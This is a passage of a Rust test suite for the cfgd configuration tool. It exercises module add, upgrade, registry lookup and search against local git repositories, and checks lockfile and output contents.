        let sig = git2::Signature::now("t", "t@example.com").unwrap();
        let commit_id = src_repo
            .commit(Some("HEAD"), &sig, &sig, "initial", &tree, &[])
            .unwrap();
        drop(tree);
        let commit_obj = src_repo.find_commit(commit_id).unwrap();
        let tag = format!("{module_name}/v{version}");
        src_repo
            .tag(&tag, commit_obj.as_object(), &sig, "release", false)
            .unwrap();

        let bare_url = cfgd_core::test_helpers::file_url(&bare);
        let mut remote = src_repo.remote("origin", &bare_url).unwrap();
        let branch = src_repo
            .head()
            .unwrap()
            .shorthand()
            .unwrap_or("master")
            .to_string();
        remote
            .push(
                &[
                    &format!("refs/heads/{branch}:refs/heads/{branch}"),
                    &format!("refs/tags/{tag}:refs/tags/{tag}"),
                ],
                None,
            )
            .unwrap();
        bare
    }

    /// Add a second commit + `<module>/<version>` tag to an existing source repo
    /// and push it. Companion to `make_bare_with_prefixed_tag`.
    fn add_prefixed_tag_to_bare(src: &Path, bare: &Path, module_name: &str, version: &str) {
        let src_repo = git2::Repository::open(src).unwrap();
        let yaml = format!(
            "apiVersion: cfgd.io/v1alpha1\nkind: Module\nmetadata:\n  name: {module_name}\n  description: v{version}\nspec: {{}}\n"
        );
        std::fs::write(src.join("module.yaml"), yaml).unwrap();
        let mut index = src_repo.index().unwrap();
        index.add_path(Path::new("module.yaml")).unwrap();
        index.write().unwrap();
        let tree_id = index.write_tree().unwrap();
        let tree = src_repo.find_tree(tree_id).unwrap();
        let sig = git2::Signature::now("t", "t@example.com").unwrap();
        let parent = src_repo.head().unwrap().peel_to_commit().unwrap();
        let commit_id = src_repo
            .commit(Some("HEAD"), &sig, &sig, "bump", &tree, &[&parent])
            .unwrap();
        drop(tree);
        let commit_obj = src_repo.find_commit(commit_id).unwrap();
        let tag = format!("{module_name}/v{version}");
        src_repo
            .tag(&tag, commit_obj.as_object(), &sig, "release", false)
            .unwrap();
        let bare_url = cfgd_core::test_helpers::file_url(bare);
        let mut remote = src_repo.remote_anonymous(&bare_url).unwrap();
        let branch = src_repo
            .head()
            .unwrap()
            .shorthand()
            .unwrap_or("master")
            .to_string();
        remote
            .push(
                &[
                    &format!("+refs/heads/{branch}:refs/heads/{branch}"),
                    &format!("refs/tags/{tag}:refs/tags/{tag}"),
                ],
                None,
            )
            .unwrap();
    }

    #[test]
    #[serial]
    fn cmd_module_add_remote_against_local_bare_adds_to_lockfile_and_profile() {
        let work = setup_config_dir();
        let _home = cfgd_core::with_test_home_guard(work.path());
        let _env =
            cfgd_core::test_helpers::EnvVarGuard::set(cfgd_core::CFGD_ALLOW_LOCAL_SOURCES_ENV, "1");

        let bare_root = tempfile::tempdir().unwrap();
        let bare = make_bare_with_module(bare_root.path(), "mymod", "v1.0.0");
        let url = format!("{}@v1.0.0", cfgd_core::to_file_url(&bare));

        let cli = test_cli(work.path());
        let printer = make_printer();
        crate::cli::RunContext::for_test(&cli, &printer, |run| {
            cmd_module_add_remote(run, &url, None, true, true)
        })
        .expect("cmd_module_add_remote happy path");

        // Lockfile created with the new module entry.
        let lockfile_path = work.path().join("modules.lock");
        assert!(lockfile_path.exists(), "modules.lock should exist");
        let lockfile_contents = std::fs::read_to_string(&lockfile_path).unwrap();
        assert!(
            lockfile_contents.contains("mymod"),
            "lockfile should list mymod: {lockfile_contents}"
        );
        assert!(
            lockfile_contents.contains("v1.0.0"),
            "lockfile pinned_ref should record v1.0.0: {lockfile_contents}"
        );

        // Profile updated with the module reference.
        let profile_yaml =
            std::fs::read_to_string(work.path().join("profiles/default.yaml")).unwrap();
        assert!(
            profile_yaml.contains("mymod"),
            "profile should reference mymod after add: {profile_yaml}"
        );
    }

    #[test]
    #[serial]
    fn cmd_module_add_remote_is_idempotent_when_module_already_in_lockfile() {
        let work = setup_config_dir();
        let _home = cfgd_core::with_test_home_guard(work.path());
        let _env =
            cfgd_core::test_helpers::EnvVarGuard::set(cfgd_core::CFGD_ALLOW_LOCAL_SOURCES_ENV, "1");

        let bare_root = tempfile::tempdir().unwrap();
        let bare = make_bare_with_module(bare_root.path(), "mymod", "v1.0.0");
        let url = format!("{}@v1.0.0", cfgd_core::to_file_url(&bare));

        let cli = test_cli(work.path());
        let printer1 = make_printer();
        crate::cli::RunContext::for_test(&cli, &printer1, |run| {
            cmd_module_add_remote(run, &url, None, true, true)
        })
        .unwrap();
        // Second invocation hits the "already in lockfile" early return.
        let (printer2, buf) =
            cfgd_core::output::Printer::for_test_at(cfgd_core::output::Verbosity::Normal);
        crate::cli::RunContext::for_test(&cli, &printer2, |run| {
            cmd_module_add_remote(run, &url, None, true, true)
        })
        .expect("a second add of the same module is a no-op");
        drop(printer2);

        let output = cfgd_core::test_helpers::captured_text(&buf);
        assert!(
            output.contains("already in the lockfile"),
            "second add should report idempotent skip: {output}"
        );
    }

    #[test]
    #[serial]
    fn cmd_module_add_remote_bails_when_local_module_with_same_name_exists() {
        let work = setup_config_dir();
        let _home = cfgd_core::with_test_home_guard(work.path());
        let _env =
            cfgd_core::test_helpers::EnvVarGuard::set(cfgd_core::CFGD_ALLOW_LOCAL_SOURCES_ENV, "1");

        // Seed a local module under <config>/modules/<name>/ so the
        // local-vs-remote name collision check fires.
        let local_mod_yaml =
            "apiVersion: cfgd.io/v1alpha1\nkind: Module\nmetadata:\n  name: mymod\nspec: {}\n";
        make_module(work.path(), "mymod", local_mod_yaml);
        // Only the names are asked for, so a sibling that does not parse is not
        // this refusal's business.
        make_module(work.path(), "broken", "kind: Module\n");

        let bare_root = tempfile::tempdir().unwrap();
        let bare = make_bare_with_module(bare_root.path(), "mymod", "v1.0.0");
        let url = format!("{}@v1.0.0", cfgd_core::to_file_url(&bare));

        let cli = test_cli(work.path());
        let printer = make_printer();
        let err = crate::cli::RunContext::for_test(&cli, &printer, |run| {
            cmd_module_add_remote(run, &url, None, true, true)
        })
        .expect_err("local-module collision should refuse to proceed");
        let msg = err.to_string();
        assert!(
            msg.contains("Local module") && msg.contains("mymod"),
            "error should mention the local-module collision: {msg}"
        );
    }

    #[test]
    #[serial]
    fn cmd_module_upgrade_against_local_bare_replaces_lockfile_entry() {
        let work = setup_config_dir();
        let _home = cfgd_core::with_test_home_guard(work.path());
        let _env =
            cfgd_core::test_helpers::EnvVarGuard::set(cfgd_core::CFGD_ALLOW_LOCAL_SOURCES_ENV, "1");

        let bare_root = tempfile::tempdir().unwrap();
        let bare = make_bare_with_module(bare_root.path(), "mymod", "v1.0.0");
        let url_v1 = format!("{}@v1.0.0", cfgd_core::to_file_url(&bare));

        let cli = test_cli(work.path());
        let printer = make_printer();
        crate::cli::RunContext::for_test(&cli, &printer, |run| {
            cmd_module_add_remote(run, &url_v1, None, true, true)
        })
        .unwrap();

        // Capture v1 lockfile state for comparison.
        let lock_v1 = std::fs::read_to_string(work.path().join("modules.lock")).unwrap();
        assert!(lock_v1.contains("v1.0.0"));

        let cache_base = crate::cli::module_cache_dir(&cli).unwrap();
        let repo_url = cfgd_core::to_file_url(&bare);
        let checkout =
            |r: &str| modules::git_checkout_dir(&cache_base, &repo_url, Some(r)).unwrap();
        assert!(checkout("v1.0.0").is_dir(), "the add checked out v1.0.0");

        // Push v2 to the bare repo.
        let src = bare_root.path().join("src");
        add_tag_to_bare(&src, &bare, "v2.0.0");

        // Upgrade to v2.0.0.
        crate::cli::RunContext::for_test(&cli, &printer, |run| {
            cmd_module_upgrade(run, "mymod", Some("v2.0.0"), true, true)
        })
        .expect("upgrade to v2.0.0 should succeed");

        let lock_v2 = std::fs::read_to_string(work.path().join("modules.lock")).unwrap();
        assert!(
            lock_v2.contains("v2.0.0"),
            "lockfile should now pin v2.0.0: {lock_v2}"
        );
        assert!(
            !lock_v2.contains("v1.0.0"),
            "lockfile should advance past v1.0.0: {lock_v2}"
        );
        assert!(
            checkout("v1.0.0").is_dir(),
            "links deployed from v1.0.0 still read its tree until the next apply"
        );
        assert!(
            checkout("v2.0.0").is_dir(),
            "the upgrade checked out v2.0.0"
        );

        let mut loaded = std::collections::HashMap::new();
        modules::load_locked_modules(work.path(), &cache_base, &mut loaded, &printer)
            .expect("the upgraded lockfile loads");
        assert_eq!(
            loaded.get("mymod").map(|m| m.dir.clone()),
            Some(checkout("v2.0.0")),
            "the upgraded entry loads from v2.0.0's tree"
        );
    }

    #[test]
    #[serial]
    fn cmd_module_upgrade_returns_early_when_module_not_in_lockfile() {
        let work = setup_config_dir();
        let _home = cfgd_core::with_test_home_guard(work.path());
        let _env =
            cfgd_core::test_helpers::EnvVarGuard::set(cfgd_core::CFGD_ALLOW_LOCAL_SOURCES_ENV, "1");

        let cli = test_cli(work.path());
        let printer = make_printer();
        let err = crate::cli::RunContext::for_test(&cli, &printer, |run| {
            cmd_module_upgrade(run, "ghost", Some("v9.9.9"), true, true)
        })
        .expect_err("upgrading a non-tracked module should error");
        let msg = err.to_string();
        assert!(
            msg.contains("not found") || msg.contains("ghost"),
            "error should explain that the module isn't tracked: {msg}"
        );
    }

    #[test]
    #[serial]
    fn cmd_module_upgrade_no_ref_resolves_highest_published_tag() {
        // Regression for the no-ref "latest" arm. Module versions are git tags
        // named `<module>/<version>`. Install pins `mymod/v1.0.0`; a newer
        // `mymod/v2.0.0` tag is published. `cfgd module upgrade mymod` (no
        // --ref) must resolve "latest" to the highest published tag
        // (mymod/v2.0.0) and advance the lockfile — NOT resolve default-branch
        // HEAD and short-circuit at "already at this version".
        let work = setup_config_dir();
        let _home = cfgd_core::with_test_home_guard(work.path());
        let _env =
            cfgd_core::test_helpers::EnvVarGuard::set(cfgd_core::CFGD_ALLOW_LOCAL_SOURCES_ENV, "1");

        let bare_root = tempfile::tempdir().unwrap();
        let bare = make_bare_with_prefixed_tag(bare_root.path(), "mymod", "1.0.0");
        let url_v1 = format!("{}@mymod/v1.0.0", cfgd_core::to_file_url(&bare));

        let cli = test_cli(work.path());
        let printer1 = make_printer();
        crate::cli::RunContext::for_test(&cli, &printer1, |run| {
            cmd_module_add_remote(run, &url_v1, None, true, true)
        })
        .unwrap();

        // Capture the v1 commit the lockfile pinned, then publish v2.
        let lockfile_v1 = modules::load_lockfile(&config_dir(&cli)).unwrap();
        let entry_v1 = lockfile_v1
            .modules
            .iter()
            .find(|e| e.name == "mymod")
            .expect("mymod locked at v1");
        let commit_v1 = entry_v1.commit.clone();
        assert_eq!(entry_v1.pinned_ref, "mymod/v1.0.0");

        let src = bare_root.path().join("src");
        add_prefixed_tag_to_bare(&src, &bare, "mymod", "2.0.0");

        // No --ref: must resolve and advance to mymod/v2.0.0.
        let (printer2, buf2) =
            cfgd_core::output::Printer::for_test_at(cfgd_core::output::Verbosity::Normal);
        crate::cli::RunContext::for_test(&cli, &printer2, |run| {
            cmd_module_upgrade(run, "mymod", None, true, true)
        })
        .expect("no-ref upgrade should resolve and apply the latest tag");
        drop(printer2);

        let out = cfgd_core::test_helpers::captured_text(&buf2);
        // The resolution is reported by the `New Ref` row: the run RESOLVED a
        // ref the invocation never named, so the comparison block is where the
        // reader learns which one.
        assert!(
            out.contains("New Ref") && out.contains("mymod/v2.0.0"),
            "no-ref arm should name the tag it resolved: {out}"
        );

        let lockfile_v2 = modules::load_lockfile(&config_dir(&cli)).unwrap();
        let entry_v2 = lockfile_v2
            .modules
            .iter()
            .find(|e| e.name == "mymod")
            .expect("mymod still locked");
        assert_eq!(
            entry_v2.pinned_ref, "mymod/v2.0.0",
            "lockfile pinned_ref should advance to the full v2 tag"
        );
        assert_ne!(
            entry_v2.commit, commit_v1,
            "lockfile commit should move off the v1 commit"
        );
    }

    #[test]
    #[serial]
    fn cmd_module_upgrade_no_ref_errors_when_no_published_versions() {
        // The registry model is tag-based: with no `<module>/v*` tags the
        // no-ref upgrade must surface a clear error rather than silently
        // falling back to a branch HEAD.
        let work = setup_config_dir();
        let _home = cfgd_core::with_test_home_guard(work.path());
        let _env =
            cfgd_core::test_helpers::EnvVarGuard::set(cfgd_core::CFGD_ALLOW_LOCAL_SOURCES_ENV, "1");

        // `make_bare_with_module` tags the commit `v1.0.0` (no `mymod/` prefix),
        // so there is no `mymod/v*` version tag for "latest" to resolve.
        let bare_root = tempfile::tempdir().unwrap();
        let bare = make_bare_with_module(bare_root.path(), "mymod", "v1.0.0");
        let url_v1 = format!("{}@v1.0.0", cfgd_core::to_file_url(&bare));

        let cli = test_cli(work.path());
        let printer1 = make_printer();
        crate::cli::RunContext::for_test(&cli, &printer1, |run| {
            cmd_module_add_remote(run, &url_v1, None, true, true)
        })
        .unwrap();

        let lock_before = std::fs::read_to_string(work.path().join("modules.lock")).unwrap();

        let printer2 = make_printer();
        let err = crate::cli::RunContext::for_test(&cli, &printer2, |run| {
            cmd_module_upgrade(run, "mymod", None, true, true)
        })
        .expect_err("a module with no published versions fails the add");
        let msg = err.to_string();
        assert!(
            msg.contains("No published versions") && msg.contains("mymod"),
            "error should explain there are no published versions: {msg}"
        );

        // Lockfile untouched on the error path.
        let lock_after = std::fs::read_to_string(work.path().join("modules.lock")).unwrap();
        assert_eq!(
            lock_before, lock_after,
            "lockfile must not change when no version can be resolved"
        );
    }

    #[test]
    #[serial]
    fn cmd_module_upgrade_returns_early_when_already_at_target_commit() {
        // Drives the `new_commit == old_entry.commit` early-return arm:
        // upgrade requested against the exact tag the lockfile already pins,
        // so cmd_module_upgrade should bail with "already at this version"
        // BEFORE rewriting the lockfile.
        let work = setup_config_dir();
        let _home = cfgd_core::with_test_home_guard(work.path());
        let _env =
            cfgd_core::test_helpers::EnvVarGuard::set(cfgd_core::CFGD_ALLOW_LOCAL_SOURCES_ENV, "1");

        let bare_root = tempfile::tempdir().unwrap();
        let bare = make_bare_with_module(bare_root.path(), "mymod", "v1.0.0");
        let url_v1 = format!("{}@v1.0.0", cfgd_core::to_file_url(&bare));

        let cli = test_cli(work.path());
        let printer1 = make_printer();
        crate::cli::RunContext::for_test(&cli, &printer1, |run| {
            cmd_module_add_remote(run, &url_v1, None, true, true)
        })
        .unwrap();

        let lock_before = std::fs::read_to_string(work.path().join("modules.lock")).unwrap();

        // Re-upgrade to the SAME tag — should detect the same commit and bail.
        let (printer2, buf2) =
            cfgd_core::output::Printer::for_test_at(cfgd_core::output::Verbosity::Normal);
        crate::cli::RunContext::for_test(&cli, &printer2, |run| {
            cmd_module_upgrade(run, "mymod", Some("v1.0.0"), true, true)
        })
        .expect("re-upgrading to current ref should succeed (no-op)");
        drop(printer2);

        let out = cfgd_core::test_helpers::captured_text(&buf2);
        assert!(
            out.contains("already at this version"),
            "early-return arm should announce no-op: {out}"
        );

        // Lockfile content must not have changed — proves the early-return
        // fired BEFORE save_lockfile was called.
        let lock_after = std::fs::read_to_string(work.path().join("modules.lock")).unwrap();
        assert_eq!(
            lock_before, lock_after,
            "lockfile must be byte-identical after a same-commit upgrade"
        );
    }

    #[test]
    #[serial]
    fn cmd_module_upgrade_bails_when_target_is_a_local_module() {
        let work = setup_config_dir();
        let _home = cfgd_core::with_test_home_guard(work.path());
        let _env =
            cfgd_core::test_helpers::EnvVarGuard::set(cfgd_core::CFGD_ALLOW_LOCAL_SOURCES_ENV, "1");

        // Module exists only as a local module — no lockfile entry.
        let local_mod_yaml =
            "apiVersion: cfgd.io/v1alpha1\nkind: Module\nmetadata:\n  name: localmod\nspec: {}\n";
        make_module(work.path(), "localmod", local_mod_yaml);

        let cli = test_cli(work.path());
        let printer = make_printer();
        let err = crate::cli::RunContext::for_test(&cli, &printer, |run| {
            cmd_module_upgrade(run, "localmod", Some("v1"), true, true)
        })
        .expect_err("upgrade should refuse to touch local modules");
        let msg = err.to_string();
        assert!(
            msg.contains("local module") || msg.contains("edit it directly"),
            "error should redirect user to edit local module on disk: {msg}"
        );
    }
}

// ─── cmd_module_add_from_registry — end-to-end against a local registry ───────
//
// Drives the registry-resolution entry-point: parse `<registry>/<module>[@<tag>]`,
// load the registry URL from cfgd.yaml, optionally look up the latest tag, and
// hand off to `cmd_module_add_remote` with the assembled
// `<registry_url>//modules/<mod>@<mod>/<tag>` URL. Both the explicit-tag and
// the latest-lookup paths are exercised, plus the error arms for unknown
// registry, no matching tags, and a malformed registry reference.

#[cfg(unix)]
mod cmd_module_add_from_registry_local {
    use super::*;
    use serial_test::serial;
    use std::path::{Path, PathBuf};

    /// Init a non-bare git repo at `src_dir/<subpath>` with
    /// `modules/<mod>/module.yaml` committed and the HEAD tagged as
    /// `<mod>/v<version>`. Returns the source path so `file://<src>` can serve
    /// as the registry URL. Multiple versions can be added by calling
    /// `add_module_version`.
    fn init_registry_source(
        src_dir: &Path,
        mod_name: &str,
        version: &str,
        description: &str,
    ) -> PathBuf {
        let src_repo = git2::Repository::init(src_dir).unwrap();
        let module_rel = format!("modules/{mod_name}/module.yaml");
        let module_yaml = format!(
            "apiVersion: cfgd.io/v1alpha1\nkind: Module\nmetadata:\n  name: {mod_name}\n  description: {description}\nspec: {{}}\n"
        );
        std::fs::create_dir_all(src_dir.join("modules").join(mod_name)).unwrap();
        std::fs::write(src_dir.join(&module_rel), module_yaml).unwrap();
        let mut index = src_repo.index().unwrap();
        index.add_path(Path::new(&module_rel)).unwrap();
        index.write().unwrap();
        let tree_id = index.write_tree().unwrap();
        let tree = src_repo.find_tree(tree_id).unwrap();
        let sig = git2::Signature::now("t", "t@example.com").unwrap();
        let commit_id = src_repo
            .commit(Some("HEAD"), &sig, &sig, "add module", &tree, &[])
            .unwrap();
        drop(tree);
        let commit_obj = src_repo.find_commit(commit_id).unwrap();
        src_repo
            .tag_lightweight(
                &format!("{mod_name}/v{version}"),
                commit_obj.as_object(),
                false,
            )
            .unwrap();
        src_dir.to_path_buf()
    }

    /// Append a second tagged version on top of HEAD in an existing registry
    /// source. Used to exercise the latest-version lookup path.
    fn add_module_version(src_dir: &Path, mod_name: &str, version: &str, description: &str) {
        let src_repo = git2::Repository::open(src_dir).unwrap();
        let module_rel = format!("modules/{mod_name}/module.yaml");
        let module_yaml = format!(
            "apiVersion: cfgd.io/v1alpha1\nkind: Module\nmetadata:\n  name: {mod_name}\n  description: {description}\nspec: {{}}\n"
        );
        std::fs::write(src_dir.join(&module_rel), module_yaml).unwrap();
        let mut index = src_repo.index().unwrap();
        index.add_path(Path::new(&module_rel)).unwrap();
        index.write().unwrap();
        let tree_id = index.write_tree().unwrap();
        let tree = src_repo.find_tree(tree_id).unwrap();
        let sig = git2::Signature::now("t", "t@example.com").unwrap();
        let parent = src_repo.head().unwrap().peel_to_commit().unwrap();
        let commit_id = src_repo
            .commit(Some("HEAD"), &sig, &sig, "bump", &tree, &[&parent])
            .unwrap();
        drop(tree);
        let commit_obj = src_repo.find_commit(commit_id).unwrap();
        src_repo
            .tag_lightweight(
                &format!("{mod_name}/v{version}"),
                commit_obj.as_object(),
                false,
            )
            .unwrap();
    }

    /// Overwrite cfgd.yaml in `config_dir` so the registry entry shows up
    /// under `spec.modules.registries`. `setup_config_dir` seeded the file
    /// with the bare "profile only" shape — this replaces it wholesale rather
    /// than YAML-merging.
    fn write_cfgd_yaml_with_registry(config_dir: &Path, reg_name: &str, reg_url: &str) {
        let yaml = format!(
            "apiVersion: cfgd.io/v1alpha1\nkind: Config\nmetadata:\n  name: t\nspec:\n  profile: default\n  modules:\n    registries:\n      - name: {reg_name}\n        url: {reg_url}\n"
        );
        std::fs::write(config_dir.join("cfgd.yaml"), yaml).unwrap();
    }

    #[test]
    #[serial]
    fn cmd_module_add_from_registry_explicit_tag_writes_lockfile_and_profile() {
        let work = setup_config_dir();
        let _home = cfgd_core::with_test_home_guard(work.path());
        let _env =
            cfgd_core::test_helpers::EnvVarGuard::set(cfgd_core::CFGD_ALLOW_LOCAL_SOURCES_ENV, "1");

        let src_root = tempfile::tempdir().unwrap();
        let src = init_registry_source(src_root.path(), "alpha", "1.0.0", "Alpha module");
        let reg_url = cfgd_core::test_helpers::file_url(&src);
        write_cfgd_yaml_with_registry(work.path(), "myreg", &reg_url);

        let cli = test_cli(work.path());
        let (printer, buf) =
            cfgd_core::output::Printer::for_test_at(cfgd_core::output::Verbosity::Normal);
        crate::cli::RunContext::for_test(&cli, &printer, |run| {
            cmd_module_add_from_registry(run, "myreg/alpha@v1.0.0", true, true)
        })
        .expect("explicit-tag registry add should succeed");
        drop(printer);

        // The resolver should log the per-module URL it built before delegating.
        let out = cfgd_core::test_helpers::captured_text(&buf);
        assert!(
            out.contains("Resolved: myreg/alpha"),
            "resolver should log the assembled URL: {out}"
        );

        let lockfile = std::fs::read_to_string(work.path().join("modules.lock")).unwrap();
        assert!(
            lockfile.contains("alpha"),
            "lockfile should record the registry module: {lockfile}"
        );
        assert!(
            lockfile.contains("alpha/v1.0.0"),
            "lockfile pinned_ref should record the per-module tag: {lockfile}"
        );

        let profile_yaml =
            std::fs::read_to_string(work.path().join("profiles/default.yaml")).unwrap();
        assert!(
            profile_yaml.contains("myreg/alpha"),
            "profile should reference the registry-qualified module name: {profile_yaml}"
        );
    }

    #[test]
    #[serial]
    fn cmd_module_add_from_registry_no_tag_resolves_latest_version() {
        let work = setup_config_dir();
        let _home = cfgd_core::with_test_home_guard(work.path());
        let _env =
            cfgd_core::test_helpers::EnvVarGuard::set(cfgd_core::CFGD_ALLOW_LOCAL_SOURCES_ENV, "1");

        let src_root = tempfile::tempdir().unwrap();
        let src = init_registry_source(src_root.path(), "beta", "1.0.0", "Beta v1");
        add_module_version(&src, "beta", "2.5.0", "Beta v2.5");
        let reg_url = cfgd_core::test_helpers::file_url(&src);
        write_cfgd_yaml_with_registry(work.path(), "myreg", &reg_url);

        let cli = test_cli(work.path());
        let (printer, buf) =
            cfgd_core::output::Printer::for_test_at(cfgd_core::output::Verbosity::Normal);
        // No `@<tag>` — should fetch tags and pick the highest semver.
        crate::cli::RunContext::for_test(&cli, &printer, |run| {
            cmd_module_add_from_registry(run, "myreg/beta", true, true)
        })
        .expect("latest-version registry add should succeed");
        drop(printer);

        let out = cfgd_core::test_helpers::captured_text(&buf);
        assert!(
            out.contains("No tag specified"),
            "resolver should announce the latest-lookup fallback: {out}"
        );

        let lockfile = std::fs::read_to_string(work.path().join("modules.lock")).unwrap();
        assert!(
            lockfile.contains("beta/v2.5.0"),
            "lockfile should pin the highest available tag: {lockfile}"
        );
    }

    #[test]
    #[serial]
    fn cmd_module_add_from_registry_unknown_registry_errors() {
        let work = setup_config_dir();
        let _home = cfgd_core::with_test_home_guard(work.path());
        let _env =
            cfgd_core::test_helpers::EnvVarGuard::set(cfgd_core::CFGD_ALLOW_LOCAL_SOURCES_ENV, "1");

        // cfgd.yaml left without any registries declared.
        let cli = test_cli(work.path());
        let printer = make_printer();
        let err = crate::cli::RunContext::for_test(&cli, &printer, |run| {
            cmd_module_add_from_registry(run, "ghost-reg/foo@v1.0.0", true, true)
        })
        .expect_err("unknown registry should error");
        let msg = err.to_string();
        assert!(
            msg.contains("ghost-reg") && msg.contains("registry add"),
            "error should name the missing registry and point at the fix: {msg}"
        );
    }

    #[test]
    #[serial]
    fn cmd_module_add_from_registry_invalid_reference_format_errors() {
        let work = setup_config_dir();
        let _home = cfgd_core::with_test_home_guard(work.path());
        let _env =
            cfgd_core::test_helpers::EnvVarGuard::set(cfgd_core::CFGD_ALLOW_LOCAL_SOURCES_ENV, "1");

        let cli = test_cli(work.path());
        let printer = make_printer();
        // No slash — `parse_registry_ref` should reject this before any I/O.
        let err = crate::cli::RunContext::for_test(&cli, &printer, |run| {
            cmd_module_add_from_registry(run, "noslash", true, true)
        })
        .expect_err("bare reference without `/` should be rejected");
        let msg = err.to_string();
        assert!(
            msg.contains("registry/module"),
            "error should explain the expected reference shape: {msg}"
        );
    }

    #[test]
    #[serial]
    fn cmd_module_add_from_registry_unknown_module_errors_when_no_tags() {
        let work = setup_config_dir();
        let _home = cfgd_core::with_test_home_guard(work.path());
        let _env =
            cfgd_core::test_helpers::EnvVarGuard::set(cfgd_core::CFGD_ALLOW_LOCAL_SOURCES_ENV, "1");

        let src_root = tempfile::tempdir().unwrap();
        let src = init_registry_source(src_root.path(), "alpha", "1.0.0", "Alpha");
        let reg_url = cfgd_core::test_helpers::file_url(&src);
        write_cfgd_yaml_with_registry(work.path(), "myreg", &reg_url);

        let cli = test_cli(work.path());
        let printer = make_printer();
        // Registry resolves, but `beta` has no matching tags in the source.
        let err = crate::cli::RunContext::for_test(&cli, &printer, |run| {
            cmd_module_add_from_registry(run, "myreg/beta", true, true)
        })
        .expect_err("module with no tags should error on latest lookup");
        let msg = err.to_string();
        assert!(
            msg.contains("No tags") && msg.contains("beta"),
            "error should name the missing module: {msg}"
        );
    }

    // ─── cmd_module_search end-to-end against the local registry fixture ──
    //
    // The non-end-to-end search tests above cover the no-config / no-registries
    // early returns. These tests drive the full body: fetch_registry_modules
    // for each declared registry, filter via `filter_and_build_search_results`,
    // route to structured / wide / standard output, and the error-arm when a
    // registry fetch fails.

    #[test]
    #[serial]
    fn cmd_module_search_returns_matching_module_in_table() {
        let work = setup_config_dir();
        let _home = cfgd_core::with_test_home_guard(work.path());
        let _env =
            cfgd_core::test_helpers::EnvVarGuard::set(cfgd_core::CFGD_ALLOW_LOCAL_SOURCES_ENV, "1");

        let src_root = tempfile::tempdir().unwrap();
        let src = init_registry_source(src_root.path(), "alpha", "1.0.0", "Alpha module");
        let reg_url = cfgd_core::test_helpers::file_url(&src);
        write_cfgd_yaml_with_registry(work.path(), "myreg", &reg_url);

        let cli = test_cli(work.path());
        let (printer, buf) =
            cfgd_core::output::Printer::for_test_at(cfgd_core::output::Verbosity::Normal);
        crate::cli::RunContext::for_test(&cli, &printer, |run| cmd_module_search(run, "alph"))
            .expect("search should succeed");
        drop(printer);

        let out = cfgd_core::test_helpers::captured_text(&buf);
        assert!(
            out.contains("Search Modules: alph"),
            "header should include the query: {out}"
        );
        assert!(
            out.contains("Searched myreg"),
            "should announce per-registry scan completion: {out}"
        );
        assert!(out.contains("alpha"), "module row should appear: {out}");
        assert!(
            out.contains("v1.0.0"),
            "latest tag should render in the Latest column: {out}"
        );
    }

    #[test]
    #[serial]
    fn cmd_module_search_reports_no_matches_when_query_misses() {
        let work = setup_config_dir();
        let _home = cfgd_core::with_test_home_guard(work.path());
        let _env =
            cfgd_core::test_helpers::EnvVarGuard::set(cfgd_core::CFGD_ALLOW_LOCAL_SOURCES_ENV, "1");

        let src_root = tempfile::tempdir().unwrap();
        let src = init_registry_source(src_root.path(), "alpha", "1.0.0", "Alpha module");
        let reg_url = cfgd_core::test_helpers::file_url(&src);
        write_cfgd_yaml_with_registry(work.path(), "myreg", &reg_url);

        let cli = test_cli(work.path());
        let (printer, buf) =
            cfgd_core::output::Printer::for_test_at(cfgd_core::output::Verbosity::Normal);
        crate::cli::RunContext::for_test(&cli, &printer, |run| {
            cmd_module_search(run, "no-such-name")
        })
        .expect("search should succeed");
        drop(printer);

        let out = cfgd_core::test_helpers::captured_text(&buf);
        assert!(
            out.contains("Search Modules: no-such-name"),
            "header should include the (missing) query: {out}"
        );
        assert!(
            out.contains("No modules found matching your query"),
            "empty-result message should render: {out}"
        );
    }

    #[test]
    #[serial]
    fn cmd_module_search_wide_format_includes_registry_column() {
        let work = setup_config_dir();
        let _home = cfgd_core::with_test_home_guard(work.path());
        let _env =
            cfgd_core::test_helpers::EnvVarGuard::set(cfgd_core::CFGD_ALLOW_LOCAL_SOURCES_ENV, "1");

        let src_root = tempfile::tempdir().unwrap();
        let src = init_registry_source(src_root.path(), "alpha", "1.0.0", "Alpha module");
        let reg_url = cfgd_core::test_helpers::file_url(&src);
        write_cfgd_yaml_with_registry(work.path(), "myreg", &reg_url);

        let mut cli = test_cli(work.path());
        cli.output = super::OutputFormatArg(cfgd_core::output::OutputFormat::Wide);
        let (printer, cap) = cfgd_core::output::Printer::for_test_doc_with_format(
            cfgd_core::output::OutputFormat::Wide,
        );
        crate::cli::RunContext::for_test(&cli, &printer, |run| cmd_module_search(run, "alph"))
            .expect("wide search should succeed");
        drop(printer);

        let out = cap.human();
        assert!(
            out.contains("Registry"),
            "wide table should include a Registry column: {out}"
        );
        assert!(
            out.contains("myreg"),
            "registry name should render in the Registry column: {out}"
        );
        assert!(
            out.contains("Alpha module"),
            "description should render in the Description column: {out}"
        );
    }

    #[test]
    #[serial]
    fn cmd_module_search_json_emits_results_array() {
        let work = setup_config_dir();
        let _home = cfgd_core::with_test_home_guard(work.path());
        let _env =
            cfgd_core::test_helpers::EnvVarGuard::set(cfgd_core::CFGD_ALLOW_LOCAL_SOURCES_ENV, "1");

        let src_root = tempfile::tempdir().unwrap();
        let src = init_registry_source(src_root.path(), "alpha", "1.0.0", "Alpha module");
        let reg_url = cfgd_core::test_helpers::file_url(&src);
        write_cfgd_yaml_with_registry(work.path(), "myreg", &reg_url);

        let cli = test_cli_json(work.path());
        let (printer, cap) = cfgd_core::output::Printer::for_test_doc();
        crate::cli::RunContext::for_test(&cli, &printer, |run| cmd_module_search(run, "alpha"))
            .expect("json search should succeed");
        drop(printer);

        let json = cap.json().expect("doc captured json");
        let arr = json
            .as_array()
            .expect("structured output should be an array");
        assert_eq!(arr.len(), 1, "should emit exactly one result");
        // `name` is registry-qualified (`<registry>/<module>`) so callers can
        // round-trip it back through `cfgd module add` without losing context.
        assert_eq!(arr[0]["name"], "myreg/alpha");
        assert_eq!(arr[0]["registry"], "myreg");
        assert_eq!(arr[0]["version"], "v1.0.0");
        assert_eq!(arr[0]["description"], "Alpha module");
    }

    #[test]
    #[serial]
    fn cmd_module_search_unreachable_registry_emits_failure_warning() {
        let work = setup_config_dir();
        let _home = cfgd_core::with_test_home_guard(work.path());
        let _env =
            cfgd_core::test_helpers::EnvVarGuard::set(cfgd_core::CFGD_ALLOW_LOCAL_SOURCES_ENV, "1");

        // Point the registry URL at a path that doesn't exist — the
        // file:// resolver should fail to clone, the search should NOT
        // bail (it should continue to the empty-results print), and the
